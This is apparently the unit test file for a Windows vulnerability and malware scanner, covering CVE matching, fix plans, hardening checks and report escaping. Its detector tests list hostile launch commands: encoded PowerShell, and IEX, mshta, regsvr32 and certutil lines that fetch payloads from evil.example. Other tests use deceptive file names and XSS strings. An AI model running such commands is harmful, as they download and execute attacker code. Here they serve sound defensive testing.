"""Tests that run anywhere: no network, no Windows calls, no real CVE database.

    python -m unittest discover -s tests
"""
import gzip
import hashlib
import json
import os
import platform
import re
import socket
import sys
import tempfile
import threading
import unittest
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from wvs import actions, ai, cve_fetcher, fix_matrix, hardening, malware_scan, matcher, report, virus_scan  # noqa: E402
from wvs.cve_fetcher import CveStore, FeedSync, MemoryStore, trim_cve  # noqa: E402
from wvs.inventory import DEMO_INVENTORY, describe_os  # noqa: E402
from wvs.matcher import Matcher, affected_status, parse_range  # noqa: E402
from wvs.versioncmp import compare_versions, parse_cpe, version_in_range  # noqa: E402

WIN11 = describe_os('Windows 10 Pro', '26200', 9000, '25H2', 'Professional', 'Client', 'AMD64')


def app(name, version, publisher=''):
    return {'name': name, 'version': version, 'publisher': publisher}


def inv(*software, os_info=None, hotfixes=()):
    return {'os': os_info or {}, 'software': list(software), 'hotfixes': list(hotfixes)}


def cfg_cve(cid, *criteria, published='2026-06-01', node_op='OR', conf_op='OR', nodes=None):
    """A trimmed record with NVD configurations. criteria: (cpe, bounds dict)."""
    if nodes is None:
        nodes = [{'op': node_op, 'neg': False,
                  'match': [dict({'cpe': cpe, 'vuln': True}, **bounds) for cpe, bounds in criteria]}]
    return {'id': cid, 'published': published, 'modified': published, 'desc': 'test',
            'cvss': {'score': 7.5, 'severity': 'High'}, 'refs': [],
            'configs': [{'op': conf_op, 'neg': False, 'nodes': nodes}]}


def aff_cve(cid, vendor, product, versions, published='2026-06-01', default='', platforms=None):
    entry = {'vendor': vendor, 'product': product, 'versions': versions}
    if default:
        entry['default'] = default
    if platforms:
        entry['platforms'] = platforms
    return {'id': cid, 'published': published, 'modified': published, 'desc': 'test',
            'cvss': {'score': 9.8, 'severity': 'Critical'}, 'refs': [], 'affected': [entry]}


def ids(result):
    return sorted(f['cve_id'] for f in result['findings'])


def match(cves, inventory):
    return Matcher(MemoryStore(cves)).run(inventory)


class Versions(unittest.TestCase):
    def test_compare(self):
        self.assertEqual(compare_versions('1.0', '1.0.0'), 0)
        self.assertLess(compare_versions('3.0.0rc1', '3.0.0'), 0)
        self.assertGreater(compare_versions('1.1.1w', '1.1.1'), 0)
        self.assertLess(compare_versions('9.9', '10.0'), 0)
        self.assertLess(compare_versions('10.0.26200.9000', '10.0.26200.9711'), 0)

    def test_range(self):
        self.assertTrue(version_in_range('2.5', start_incl='2.0', end_excl='3.0'))
        self.assertFalse(version_in_range('3.0', start_incl='2.0', end_excl='3.0'))
        self.assertTrue(version_in_range('3.0', end_incl='3.0'))
        self.assertFalse(version_in_range('2.0', start_excl='2.0'))

    def test_cpe(self):
        cpe = parse_cpe(r'cpe:2.3:a:notepad-plus-plus:notepad\+\+:8.4:*:*:*:*:*:*:*')
        self.assertEqual((cpe['vendor'], cpe['product'], cpe['version']),
                         ('notepad-plus-plus', 'notepad++', '8.4'))
        self.assertIsNone(parse_cpe('not a cpe'))


RAW = {'cve': {
    'id': 'CVE-2099-0001', 'published': '2099-01-02T10:00:00.000', 'lastModified': '2099-01-03T00:00:00.000',
    'vulnStatus': 'Analyzed',
    'descriptions': [{'lang': 'es', 'value': 'hola'}, {'lang': 'en', 'value': 'A  flaw.'}],
    'metrics': {'cvssMetricV31': [
        {'type': 'Secondary', 'cvssData': {'baseScore': 5.0, 'baseSeverity': 'MEDIUM', 'vectorString': 'x'}},
        {'type': 'Primary', 'cvssData': {'baseScore': 8.8, 'baseSeverity': 'HIGH', 'vectorString': 'y'}}]},
    'references': [{'url': 'https://example.com/a'},
                   {'url': 'https://example.com/advisory', 'tags': ['Vendor Advisory']}],
    'cisaExploitAdd': '2099-01-05', 'cisaActionDue': '2099-01-26',
    'configurations': [{'nodes': [{'operator': 'OR', 'negate': False, 'cpeMatch': [
        {'vulnerable': True, 'criteria': 'cpe:2.3:a:7-zip:7-zip:*:*:*:*:*:*:*:*',
         'versionEndExcluding': '23.01'}]}]}],
    'affected': [{'affectedData': [{'vendor': '7-Zip', 'product': '7-Zip',
                                    'versions': [{'version': '0', 'lessThan': '23.01', 'status': 'affected'}]}]}],
}}


class Trim(unittest.TestCase):
    def test_record(self):
        t = trim_cve(RAW)
        self.assertEqual(t['published'], '2099-01-02')
        self.assertEqual(t['desc'], 'A flaw.')
        self.assertEqual((t['cvss']['score'], t['cvss']['severity']), (8.8, 'High'))
        self.assertEqual(t['refs'][0][0], 'https://example.com/advisory')
        self.assertEqual(t['kev']['due'], '2099-01-26')
        self.assertEqual(t['configs'][0]['nodes'][0]['match'][0]['ee'], '23.01')
        self.assertNotIn('affected', t)  # NVD configurations win over vendor ranges
        self.assertEqual(cve_fetcher.keys_of(t), {'7zip:7zip'})

    def test_vendor_ranges_kept_without_configs(self):
        raw = json.loads(json.dumps(RAW))
        del raw['cve']['configurations']
        t = trim_cve(raw)
        self.assertEqual(t['affected'][0]['versions'], [{'v': '0', 'status': 'affected', 'lt': '23.01'}])

    def test_dropped(self):
        raw = json.loads(json.dumps(RAW))
        raw['cve']['vulnStatus'] = 'Rejected'
        self.assertTrue(trim_cve(raw)['drop'])
        raw = json.loads(json.dumps(RAW))
        raw['cve']['configurations'][0]['nodes'][0]['cpeMatch'][0]['criteria'] = \
            'cpe:2.3:o:linux:linux_kernel:*:*:*:*:*:*:*:*'
        self.assertTrue(trim_cve(raw)['drop'])  # nothing that runs on Windows
        self.assertIsNone(trim_cve({'cve': {}}))


class Store(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.store = CveStore(os.path.join(self.dir.name, 'db.sqlite'))

    def tearDown(self):
        self.store.close()
        self.dir.cleanup()

    def _feed(self, records):
        text = json.dumps({'resultsPerPage': len(records), 'vulnerabilities': records}).encode('utf-8')
        path = os.path.join(self.dir.name, 'feed.json.gz')
        with gzip.open(path, 'wb') as f:
            f.write(text)
        return path, hashlib.sha256(text).hexdigest()

    def test_put_and_lookup(self):
        t = trim_cve(RAW)
        self.assertEqual(self.store.put(t), 'new')
        self.assertEqual(self.store.put(t), 'same')
        self.assertEqual(self.store.put(dict(t, modified='2099-02-01')), 'changed')
        self.assertEqual([c['id'] for c in self.store.candidates(['7zip:7zip'])], ['CVE-2099-0001'])
        self.assertEqual(self.store.put({'id': t['id'], 'modified': 'x', 'drop': True}), 'removed')
        self.assertEqual(self.store.candidates(['7zip:7zip']), [])
        self.assertEqual(self.store.count(), 0)

    def test_import_checks_the_checksum(self):
        path, sha = self._feed([RAW])
        sync = FeedSync(self.store, self.dir.name)
        with self.assertRaises(RuntimeError):
            sync.import_file(path, '0' * 64)
        self.assertEqual(self.store.count(), 0)  # rolled back
        counts = sync.import_file(path, sha)
        self.store.commit()
        self.assertEqual((counts['records'], counts['new'], self.store.count()), (1, 1, 1))


class VendorRanges(unittest.TestCase):
    def status(self, version, versions, default=''):
        entry = {'vendor': 'v', 'product': 'p', 'versions': versions}
        if default:
            entry['default'] = default
        return affected_status(version, entry)

    def test_plain_bounds(self):
        v = [{'v': '2.0', 'status': 'affected', 'lt': '2.4.1'}]
        self.assertEqual(self.status('2.3', v)[0], 'affected')
        self.assertEqual(self.status('2.3', v)[1]['fixed'], '2.4.1')
        self.assertEqual(self.status('2.4.1', v)[0], 'unknown')
        self.assertEqual(self.status('1.9', v)[0], 'unknown')
        self.assertEqual(self.status('1.5', [{'v': '0', 'status': 'affected', 'le': '1.5'}])[0], 'affected')

    def test_free_text(self):
        self.assertEqual(self.status('2.2', [{'v': '>= 2.0.0, < 2.4.1', 'status': 'affected'}])[0], 'affected')
        self.assertEqual(self.status('2.53.0', [{'v': '< 2.53.0.windows.3', 'status': 'affected'}])[0], 'affected')
        self.assertEqual(self.status('3.1', [{'v': 'before 3.2', 'status': 'affected'}])[0], 'affected')
        self.assertEqual(self.status('3.1', [{'v': '3.1', 'status': 'affected'}])[0], 'affected')
        self.assertIsNone(parse_range({'v': 'see advisory'}))
        self.assertIsNone(parse_range({'v': '16.0.1', 'lt': 'https://aka.ms/OfficeSecurityReleases'}))

    def test_chrome_repeats_the_fixed_version(self):
        v = [{'v': '149.0.7827.53', 'status': 'affected', 'lt': '149.0.7827.53'}]
        self.assertEqual(self.status('148.0.1.1', v)[0], 'affected')
        self.assertEqual(self.status('149.0.7827.53', v)[0], 'unknown')

    def test_node_gives_last_affected_per_line(self):
        v = [{'v': '22.19.0', 'status': 'affected', 'le': '22.19.0'},
             {'v': '24.9.0', 'status': 'affected', 'le': '24.9.0'}]
        status, detail = self.status('24.2.0', v, 'unaffected')
        self.assertEqual(status, 'affected')
        self.assertTrue(detail['inferred'])
        self.assertEqual(self.status('24.10.0', v, 'unaffected')[0], 'unaffected')
        self.assertEqual(self.status('23.1.0', v, 'unaffected')[0], 'unaffected')

    def test_mozilla_lists_only_fixed_lines(self):
        v = [{'v': '153.0.3', 'status': 'unaffected', 'le': '*'},
             {'v': '140.9', 'status': 'unaffected', 'le': '140.*'}]
        status, detail = self.status('150.0', v)
        self.assertEqual((status, detail['fixed']), ('affected', '153.0.3'))
        self.assertEqual(self.status('140.2', v)[1]['fixed'], '140.9')
        self.assertEqual(self.status('153.0.3', v)[0], 'unaffected')
        self.assertEqual(self.status('140.9.1', v)[0], 'unaffected')

    def test_default_affected(self):
        v = [{'v': '5.0', 'status': 'unaffected', 'le': '*'}]
        self.assertEqual(self.status('4.0', v, 'affected')[0], 'affected')
        self.assertEqual(self.status('5.1', v, 'affected')[0], 'unaffected')


class ProductMap(unittest.TestCase):
    def test_versions_from_names(self):
        t, _row = Matcher(MemoryStore([]))._app_target(app('Python 3.13.14 (64-bit)', '3.13.14150.0'))
        self.assertEqual(t['version'], '3.13.14')
        self.assertIn('python:python', t['keys'])
        t, _row = Matcher(MemoryStore([]))._app_target(app('Brave', '158.1.100.62', 'Brave Software Inc'))
        self.assertEqual(t['version'], '1.100.62')
        t, _row = Matcher(MemoryStore([]))._app_target(
            app('Microsoft Windows Desktop Runtime - 8.0.34 (x64)', '8.0.34.36622'))
        self.assertIn('microsoft:net80runtime', t['keys'])

    def test_not_comparable(self):
        m = Matcher(MemoryStore([]))
        self.assertEqual(m._app_target(app('Microsoft 365 - en-us', '16.0.1'))[1]['status'], 'not-comparable')
        self.assertEqual(m._app_target(app('Tailscale', '1.0', 'Google\\Chrome'))[1]['status'], 'not-comparable')
        self.assertIsNotNone(m._app_target(app('Tailscale', '1.104.6', 'Tailscale Inc.'))[0])

    def test_guess_keys(self):
        keys = matcher.guess_keys(app('Samsung Magician 9.0 (x64)', '9.0', 'Samsung Electronics'))
        self.assertIn('samsung:magician', keys)
        self.assertEqual(matcher.clean_name('Foo Bar version 1.2.3 (64-bit)'), 'Foo Bar')
        self.assertEqual(matcher.guess_keys(app('Root', '1.0', 'Root Inc')), set())  # too short to trust


class Matching(unittest.TestCase):
    def test_application_range(self):
        cves = [cfg_cve('CVE-1', ('cpe:2.3:a:7-zip:7-zip:*:*:*:*:*:*:*:*', {'ee': '23.01'})),
                cfg_cve('CVE-2', ('cpe:2.3:a:7-zip:7-zip:*:*:*:*:*:*:*:*', {'ee': '19.00'})),
                cfg_cve('CVE-3', ('cpe:2.3:a:7-zip:7-zip:22.01:*:*:*:*:*:*:*', {}))]
        r = match(cves, inv(app('7-Zip 22.01 (x64)', '22.01', 'Igor Pavlov')))
        self.assertEqual(ids(r), ['CVE-1', 'CVE-3'])
        f = [x for x in r['findings'] if x['cve_id'] == 'CVE-1'][0]
        self.assertEqual((f['fixed_in'], f['fix_exact'], f['confidence']), ('23.01', True, 'confirmed'))
        self.assertEqual(f['winget'], ['7zip.7zip'])

    def test_other_platforms_do_not_match(self):
        cves = [cfg_cve('CVE-A', ('cpe:2.3:a:google:chrome:*:*:*:*:*:android:*:*', {'ee': '200.0'})),
                cfg_cve('CVE-L', nodes=[
                    {'op': 'OR', 'neg': False, 'match': [
                        {'cpe': 'cpe:2.3:a:google:chrome:*:*:*:*:*:*:*:*', 'vuln': True, 'ee': '200.0'}]},
                    {'op': 'OR', 'neg': False, 'match': [
                        {'cpe': 'cpe:2.3:o:linux:linux_kernel:-:*:*:*:*:*:*:*', 'vuln': False}]}],
                    conf_op='AND'),
                cfg_cve('CVE-W', nodes=[
                    {'op': 'OR', 'neg': False, 'match': [
                        {'cpe': 'cpe:2.3:a:google:chrome:*:*:*:*:*:*:*:*', 'vuln': True, 'ee': '200.0'}]},
                    {'op': 'OR', 'neg': False, 'match': [
                        {'cpe': 'cpe:2.3:o:microsoft:windows:-:*:*:*:*:*:*:*', 'vuln': False}]}],
                    conf_op='AND')]
        r = match(cves, inv(app('Google Chrome', '150.0.1.1'), os_info=WIN11))
        self.assertEqual(ids(r), ['CVE-W'])

    def test_old_record_without_versions_is_left_out(self):
        cves = [cfg_cve('CVE-OLD', ('cpe:2.3:a:microsoft:edge:*:*:*:*:*:*:*:*', {}), published='2017-05-12'),
                cfg_cve('CVE-NEW', ('cpe:2.3:a:microsoft:edge:*:*:*:*:*:*:*:*', {}), published='2999-01-01')]
        r = match(cves, inv(app('Microsoft Edge', '158.0.1.1')))
        self.assertEqual(ids(r), ['CVE-NEW'])
        self.assertEqual(r['findings'][0]['confidence'], 'likely')
        self.assertEqual(r['unversioned'], 1)

    def test_vendor_ranges_and_sdk_bands(self):
        cves = [aff_cve('CVE-N', 'Microsoft', '.NET 8.0 runtime', [{'v': '8.0.0', 'status': 'affected', 'lt': '8.0.40'}]),
                aff_cve('CVE-S', 'Microsoft', '.NET 8.0 runtime', [{'v': '8.0.0', 'status': 'affected', 'lt': '8.0.132'}]),
                aff_cve('CVE-9', 'Microsoft', '.NET 9.0 runtime', [{'v': '9.0.0', 'status': 'affected', 'lt': '9.0.40'}])]
        r = match(cves, inv(app('Microsoft Windows Desktop Runtime - 8.0.34 (x64)', '8.0.34.36622')))
        self.assertEqual(ids(r), ['CVE-N'])
        self.assertEqual(r['findings'][0]['basis'], 'vendor')

    def test_name_match_is_labelled(self):
        cves = [cfg_cve('CVE-C', ('cpe:2.3:a:contoso:label_printer_utility:*:*:*:*:*:*:*:*', {'ee': '3.0'}))]
        r = match(cves, inv(app('Contoso Label Printer Utility', '2.1.0', 'Contoso Ltd')))
        self.assertEqual(ids(r), ['CVE-C'])
        self.assertEqual(r['findings'][0]['confidence'], 'name')
        self.assertEqual(r['coverage'][0]['status'], 'name-matched')

    def test_firefox_esr_is_kept_apart(self):
        cves = [cfg_cve('CVE-R', ('cpe:2.3:a:mozilla:firefox:*:*:*:*:-:*:*:*', {'ee': '150.0'})),
                cfg_cve('CVE-E', ('cpe:2.3:a:mozilla:firefox:*:*:*:*:esr:*:*:*', {'ee': '140.9'}))]
        self.assertEqual(ids(match(cves, inv(app('Mozilla Firefox (x64 en-US)', '140.0')))), ['CVE-R'])
        self.assertEqual(ids(match(cves, inv(app('Mozilla Firefox ESR (x64 en-US)', '140.2')))), ['CVE-E'])


class WindowsMatching(unittest.TestCase):
    CVES = [
        cfg_cve('CVE-B', ('cpe:2.3:o:microsoft:windows_11_25h2:*:*:*:*:*:*:x64:*', {'ee': '10.0.26200.9711'})),
        cfg_cve('CVE-F', ('cpe:2.3:o:microsoft:windows_11_25h2:*:*:*:*:*:*:x64:*', {'ee': '10.0.26200.8000'})),
        cfg_cve('CVE-ARM', ('cpe:2.3:o:microsoft:windows_11_25h2:*:*:*:*:*:*:arm64:*', {'ee': '10.0.26200.9711'})),
        cfg_cve('CVE-24', ('cpe:2.3:o:microsoft:windows_11_24h2:*:*:*:*:*:*:*:*', {'ee': '10.0.26100.9999'})),
        cfg_cve('CVE-OPEN', ('cpe:2.3:o:microsoft:windows_11_25h2:-:*:*:*:*:*:*:*', {}), published='2026-08-01'),
        aff_cve('CVE-V', 'Microsoft', 'Windows 11 Version 25H2',
                [{'v': '10.0.26200.0', 'status': 'affected', 'lt': '10.0.26200.9500'}],
                platforms=['x64-based Systems']),
        aff_cve('CVE-VARM', 'Microsoft', 'Windows 11 Version 25H2',
                [{'v': '10.0.26200.0', 'status': 'affected', 'lt': '10.0.26200.9500'}],
                platforms=['ARM64-based Systems']),
    ]

    def test_build_ranges(self):
        r = match(self.CVES, inv(os_info=WIN11, hotfixes=[{'kb': 'KB1', 'installed_on': '2026-09-10'}]))
        self.assertEqual(ids(r), ['CVE-B', 'CVE-V'])
        self.assertEqual(r['superseded'], 1)  # CVE-OPEN: an update came after it was published
        self.assertEqual(r['coverage'][0]['name'], 'Windows 11 Pro')  # registry name corrected by build

    def test_open_record_without_a_later_update(self):
        r = match(self.CVES, inv(os_info=WIN11, hotfixes=[{'kb': 'KB1', 'installed_on': '2026-07-01'}]))
        self.assertIn('CVE-OPEN', ids(r))
        f = [x for x in r['findings'] if x['cve_id'] == 'CVE-OPEN'][0]
        self.assertEqual(f['confidence'], 'likely')

    def test_describe_os_reads_the_build_not_the_name(self):
        self.assertEqual((WIN11['family'], WIN11['version']), ('11', '10.0.26200.9000'))
        self.assertEqual(DEMO_INVENTORY['os']['family'], '10')


class FixPlan(unittest.TestCase):
    def findings(self):
        cves = [aff_cve('CVE-1', 'python', 'python', [{'v': '0', 'status': 'affected', 'lt': '3.13.18'}]),
                aff_cve('CVE-2', 'python', 'python', [{'v': '0', 'status': 'affected', 'lt': '3.13.16'}]),
                aff_cve('CVE-3', 'python', 'python', [{'v': '0', 'status': 'affected', 'lt': '3.16.0'}]),
                cfg_cve('CVE-4', ('cpe:2.3:o:microsoft:windows_11_25h2:*:*:*:*:*:*:*:*', {'ee': '10.0.26200.9711'}))]
        cves[1]['kev'] = {'added': '2026-06-02', 'due': '2026-06-23', 'action': ''}
        return match(cves, inv(app('Python 3.13.14 (64-bit)', '3.13.14150.0'), os_info=WIN11))['findings']

    def test_plan(self):
        plan = fix_matrix.build_plan(self.findings(), {'python.python.3.13'})
        py = [p for p in plan if p['component'] == 'app'][0]
        self.assertEqual((py['target_version'], py['later_line_version'], py['later_line_count']),
                         ('3.13.18', '3.16.0', 1))
        self.assertEqual(py['command'], 'winget upgrade --id Python.Python.3.13 --exact --source winget '
                                        '--silent --accept-package-agreements --accept-source-agreements '
                                        '--disable-interactivity')
        self.assertEqual(plan[0]['product'], py['product'])  # the exploited one comes first
        win = [p for p in plan if p['component'] == 'os'][0]
        self.assertEqual((win['method'], win['target_version']), ('windows-update', 'build 26200.9711'))

    def test_combined_command(self):
        plan = fix_matrix.build_plan(self.findings(), {'python.python.3.13'})
        plan.append({'method': 'winget', 'winget_id': 'Some.Name', 'confidence': 'name'})
        # only real winget updates; Windows Update and name-only matches stay out
        self.assertEqual(fix_matrix.combined_command(plan),
                         'powershell -NoProfile -Command "%s"' % plan[0]['command'])
        plan.append(dict(plan[0], winget_id='Git.Git'))
        self.assertEqual(fix_matrix.combined_command(plan).count('; winget upgrade --id Git.Git --exact'), 1)
        self.assertEqual(fix_matrix.combined_command([]), '')

    def test_plan_groups_upgrade_old_reports(self):
        old = {'method': 'winget', 'command': 'winget upgrade --id Git.Git --exact --source winget',
               'confidence': 'mapped'}
        groups = fix_matrix.plan_groups([old, {'method': 'manual', 'confidence': 'mapped'},
                                         {'method': 'manual', 'confidence': 'name'}])
        self.assertEqual([t for t, _ in groups], ['Update with winget', 'Update by hand',
                                                  'Matched by name only: check before acting'])
        self.assertEqual(old['winget_id'], 'Git.Git')
        self.assertIn('--accept-package-agreements', old['command'])

    def test_winget_only_when_installed_through_it(self):
        plan = fix_matrix.build_plan(self.findings(), set())
        self.assertEqual([p['method'] for p in plan if p['component'] == 'app'], ['manual'])

    def test_matrix_and_script(self):
        rows = fix_matrix.build_matrix(self.findings())
        self.assertEqual((rows[0]['cve_id'], rows[0]['priority']), ('CVE-2', 'Now'))
        self.assertIn('CISA KEV', rows[0]['action'])
        script = fix_matrix.render_fix_script(
            fix_matrix.build_plan(self.findings(), {'python.python.3.13'}),
            [{'status': 'fail', 'severity': 'High', 'title': 'T', 'commands': ['Set-Thing 1']},
             {'status': 'pass', 'severity': 'High', 'title': 'P', 'commands': ['Never-Shown']}])
        self.assertIn('\r\nwinget upgrade --id Python.Python.3.13', script)
        self.assertIn('\r\n# Set-Thing 1', script)
        self.assertNotIn('Never-Shown', script)


class Virus(unittest.TestCase):
    def test_parse(self):
        raw = {'status': {'AntivirusEnabled': True, 'RealTimeProtectionEnabled': False,
                          'AntivirusSignatureLastUpdated': '/Date(1796558400000)/',
                          'AntivirusSignatureAge': 2, 'QuickScanAge': 4294967295},
               'products': {'displayName': 'Windows Defender', 'productState': 397568},
               'threats': [{'ThreatID': 7, 'ThreatName': 'Trojan:Win32/Test', 'SeverityID': 5, 'IsActive': True}],
               'detections': [{'ThreatID': 7, 'ThreatStatusID': 1, 'InitialDetectionTime': '/Date(1796558400000)/',
                               'Resources': ['file:_C:\\x\\a.exe|https://h.example/f?sig=SECRET&t=1']}]}
        v = virus_scan.parse_collected(raw)
        self.assertTrue(v['defender']['enabled'])
        self.assertFalse(v['defender']['realtime'])
        self.assertIsNone(v['defender']['quick_scan_age_days'])
        self.assertEqual(v['products'], [{'name': 'Windows Defender', 'enabled': True, 'up_to_date': True}])
        d = v['detections'][0]
        self.assertEqual((d['threat'], d['severity'], d['handled']), ('Trojan:Win32/Test', 'Critical', False))
        self.assertNotIn('SECRET', d['resources'][0])
        self.assertEqual(len(virus_scan.VirusScanner._findings(dict(v, scans=[]))), 1)

    def test_helpers(self):
        self.assertEqual(virus_scan.product_state(393472), (False, True))
        self.assertEqual(virus_scan.product_state(397584), (True, False))
        self.assertEqual(virus_scan.parse_clam_output('C:\\a\\b.exe: Win.Test.EICAR_HDB-1 FOUND\nC:\\ok.txt: OK'),
                         [{'path': 'C:\\a\\b.exe', 'signature': 'Win.Test.EICAR_HDB-1'}])


class Malware(unittest.TestCase):
    def test_parse_command(self):
        pc = malware_scan.parse_command
        self.assertEqual(pc('"C:\\a b\\c.exe" -x'), ('C:\\a b\\c.exe', '-x'))
        self.assertEqual(pc('C:\\Program Files\\A B\\x.exe /run'), ('C:\\Program Files\\A B\\x.exe', '/run'))
        self.assertEqual(pc('notepad'), ('notepad', ''))
        self.assertEqual(pc(''), ('', ''))

    def test_suspicious_commands(self):
        bad = ['powershell.exe -nop -w hidden -enc ' + 'QUJD' * 12,
               'powershell -c "IEX (New-Object Net.WebClient).DownloadString(\'http://x/a.ps1\')"',
               'mshta.exe http://evil.example/a.hta',
               'regsvr32 /s /n /u /i:http://evil.example/x.sct scrobj.dll',
               'certutil -urlcache -split -f http://evil.example/a.exe a.exe',
               'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";alert(1)']
        for cmd in bad:
            self.assertTrue(malware_scan.suspicious_command(cmd), cmd)
        good = ['"C:\\Program Files\\Git\\cmd\\git.exe" fetch', 'powershell.exe -File C:\\scripts\\backup.ps1',
                'C:\\Windows\\System32\\rundll32.exe shell32.dll,Control_RunDLL', 'regsvr32 /s my.dll']
        for cmd in good:
            self.assertEqual(malware_scan.suspicious_command(cmd), '', cmd)

    def test_filenames(self):
        cf = malware_scan.classify_filename
        self.assertEqual(cf('invoice.pdf.exe')[0], 'High')
        self.assertEqual(cf('photo\u202egpj.exe')[0], 'High')
        self.assertEqual(cf('report.txt' + ' ' * 20 + '.scr')[0], 'High')
        self.assertIsNone(cf('setup.exe'))
        self.assertIsNone(cf('archive.tar.gz'))
        self.assertIsNone(cf('notes.v2.pdf'))

    def test_hosts(self):
        h = malware_scan.parse_hosts(
            '# comment\n127.0.0.1 localhost\n0.0.0.0 ads.example.net tracker.example.org\n'
            '10.1.2.3 nas.home\n0.0.0.0 update.microsoft.com\n6.6.6.6 www.paypal.com # x\n')
        self.assertEqual(h['blocked_other'], 2)
        self.assertEqual(h['custom'], [('10.1.2.3', 'nas.home')])
        self.assertEqual(h['blocked_security'], [('0.0.0.0', 'update.microsoft.com')])
        self.assertEqual(h['redirected'], [('6.6.6.6', 'www.paypal.com')])


class Hardening(unittest.TestCase):
    GOOD = {'today': '2026-12-06',
            'defender': {'available': True, 'enabled': True, 'realtime': True, 'tamper_protection': True,
                         'signature_age_days': 0, 'signature_version': '1', 'quick_scan_age_days': 2,
                         'quick_scan_end': '2026-12-04 10:00'},
            'preferences': {'MAPSReporting': 2, 'PUAProtection': 1, 'EnableControlledFolderAccess': 1,
                            'EnableNetworkProtection': 1},
            'av_products': [{'name': 'Windows Defender', 'enabled': True, 'up_to_date': True}],
            'firewall': [{'name': n, 'enabled': True} for n in ('Domain', 'Private', 'Public')],
            'users': [{'name': 'me', 'enabled': True, 'password_required': True, 'sid': 'S-1-5-21-1-1001'},
                      {'name': 'Guest', 'enabled': False, 'password_required': False, 'sid': 'S-1-5-21-1-501'}],
            'bitlocker': 1, 'user_is_admin': False,
            'net_accounts': 'a: Never\nb: 0\nc: 42\nd: 12\ne: None\nf: 10\ng: 10\nh: 10\ni: WORKSTATION',
            'hotfix_dates': ['2026-11-16'],
            'os': {'family': '11', 'display_version': '25H2', 'edition': 'Professional'},
            'services': {'RemoteRegistry': 4},
            'reg': {'EnableLUA': 1, 'ConsentPromptBehaviorAdmin': 5, 'fDenyTSConnections': 1, 'RdpNla': 1,
                    'fAllowToGetHelp': 0, 'RunAsPPL': 1, 'SecureBoot': 1, 'HideFileExt': 0,
                    'DisableAutoplay': 1, 'DefaultPassword': False, 'RebootRequired': False}}

    def by_id(self, facts):
        return {i['id']: i for i in hardening.evaluate(facts)}

    def test_clean_machine_passes(self):
        items = hardening.evaluate(self.GOOD)
        self.assertEqual([i['id'] for i in items if i['status'] != 'pass'], [])
        self.assertGreater(len(items), 25)

    def test_weak_machine(self):
        bad = json.loads(json.dumps(self.GOOD))
        bad['defender'].update(realtime=False, signature_age_days=20)
        bad['firewall'][2]['enabled'] = False
        bad['users'][1]['enabled'] = True
        bad['reg'].update(EnableLUA=0, fDenyTSConnections=0, RdpNla=0, SMB1=1, AutoAdminLogon='1',
                          DefaultPassword=True, NoAutoUpdate=1, PauseUpdatesExpiryTime='2027-01-01T00:00:00Z')
        bad['hotfix_dates'] = ['2026-06-01']
        bad['os'] = {'family': '10', 'display_version': '22H2', 'edition': 'Professional'}
        bad['net_accounts'] = 'a: Never\nb: 0\nc: 42\nd: 0\ne: None\nf: Never\ng: 30\nh: 30\ni: WORKSTATION'
        r = self.by_id(bad)
        for key in ('av-realtime', 'av-signatures', 'firewall', 'guest', 'uac', 'rdp-nla', 'smb1',
                    'autologon', 'updates-auto', 'updates-paused', 'updates-recent', 'os-supported'):
            self.assertEqual(r[key]['status'], 'fail', key)
        self.assertEqual((r['autologon']['severity'], r['os-supported']['severity']), ('Critical', 'Critical'))
        self.assertEqual(r['firewall']['current'], 'Off for: Public')
        self.assertEqual(r['rdp']['status'], 'warn')
        self.assertEqual(r['password-length']['status'], 'warn')
        self.assertEqual(r['lockout']['status'], 'warn')
        self.assertEqual(hardening.evaluate(bad)[0]['status'], 'fail')  # worst first

    def test_third_party_antivirus(self):
        facts = json.loads(json.dumps(self.GOOD))
        facts['defender'].update(enabled=False, realtime=False)
        facts['av_products'] = [{'name': 'Other AV', 'enabled': True, 'up_to_date': True}]
        r = self.by_id(facts)
        self.assertEqual((r['av-active']['status'], r['av-current']['status']), ('pass', 'pass'))
        self.assertNotIn('av-realtime', r)

    def test_net_accounts_by_position(self):
        german = ('Abmeldung erzwingen nach:  Nie\nMin. Kennwortalter (Tage):  0\nMax. Kennwortalter (Tage):  42\n'
                  'Minimale Kennwortlaenge:  8\nKennwortchronik:  Keine\nSperrschwelle:  Nie\n'
                  'Sperrdauer (Minuten):  30\nSperrfenster (Minuten):  30\nRolle:  ARBEITSSTATION\n')
        self.assertEqual(hardening.parse_net_accounts(german), {'min_length': 8, 'lockout_threshold': 0})


class Reports(unittest.TestCase):
    def test_html_escapes_what_it_shows(self):
        nasty = '<script>alert(1)</script>'
        cves = [cfg_cve('CVE-X', ('cpe:2.3:a:7-zip:7-zip:*:*:*:*:*:*:*:*', {'ee': '99'}))]
        cves[0]['desc'] = nasty
        cves[0]['refs'] = [['javascript:alert(1)', '']]
        found = match(cves, inv(app('7-Zip 22.01 ' + nasty, '22.01')))
        result = {'meta': {'host': nasty, 'os_label': 'x', 'generated': 'now', 'notes': [],
                           'database': {'records': 1}},
                  'inventory': {'software': []},
                  'vulnerabilities': {'findings': fix_matrix.build_matrix(found['findings']), 'name_matches': [],
                                      'plan': fix_matrix.build_plan(found['findings']),
                                      'coverage': found['coverage'], 'superseded': 0, 'unversioned': 0},
                  'virus': None,
                  'malware': {'findings': [{'severity': 'High', 'category': 'File', 'title': nasty,
                                            'detail': nasty, 'path': nasty, 'fix': ''}],
                              'stats': {}, 'notes': [nasty]},
                  'hardening': None}
        html = report.render_html(result)
        self.assertNotIn(nasty, html)
        self.assertNotIn('href="javascript', html)
        self.assertIn('CVE-X', html)
        self.assertEqual(report.first_steps(result)[0][0], 'High')


class CommandLine(unittest.TestCase):
    def test_demo_run(self):
        import io
        from contextlib import redirect_stdout
        import winvulnscan
        with tempfile.TemporaryDirectory() as out:
            buf = io.StringIO()
            with redirect_stdout(buf):
                code = winvulnscan.main(['--demo', '--out', out])
            self.assertEqual(code, 2)  # the sample PC has exploited CVEs
            files = sorted(os.listdir(out))
            self.assertEqual([f.rsplit('.', 1)[1] for f in files], ['ps1', 'csv', 'html', 'json'])
            with open(os.path.join(out, [f for f in files if f.endswith('.json')][0]), encoding='utf-8') as f:
                data = json.load(f)
            vuln = data['vulnerabilities']
            self.assertGreater(len(vuln['findings']), 50)
            self.assertTrue(any(p['component'] == 'os' for p in vuln['plan']))
            self.assertIsNone(data['malware'])  # host checks do not run on sample data
            self.assertIn('Demo run', buf.getvalue())


class FixActions(unittest.TestCase):
